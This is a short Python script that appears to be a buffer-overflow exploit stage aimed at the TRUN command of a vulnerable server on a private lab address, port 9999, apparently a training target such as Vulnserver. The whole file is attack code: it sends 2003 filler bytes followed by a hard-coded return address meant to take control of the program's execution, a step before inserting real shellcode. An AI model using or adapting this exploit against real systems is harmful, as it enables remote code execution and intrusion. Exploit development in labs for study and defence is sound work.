#!/usr/bin/python3
import sys, socket

shellcode = b"C" * 2003 + b"\xaf\x11\x50\x62"
 
try:
    soc = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    soc.connect(('10.10.1.129', 9999))
    pyload = b'TRUN /.:/' + shellcode
    soc.send(pyload)
    soc.close()
except:
    print("Error: Unable to establish connection with Server")
    sys.exit()
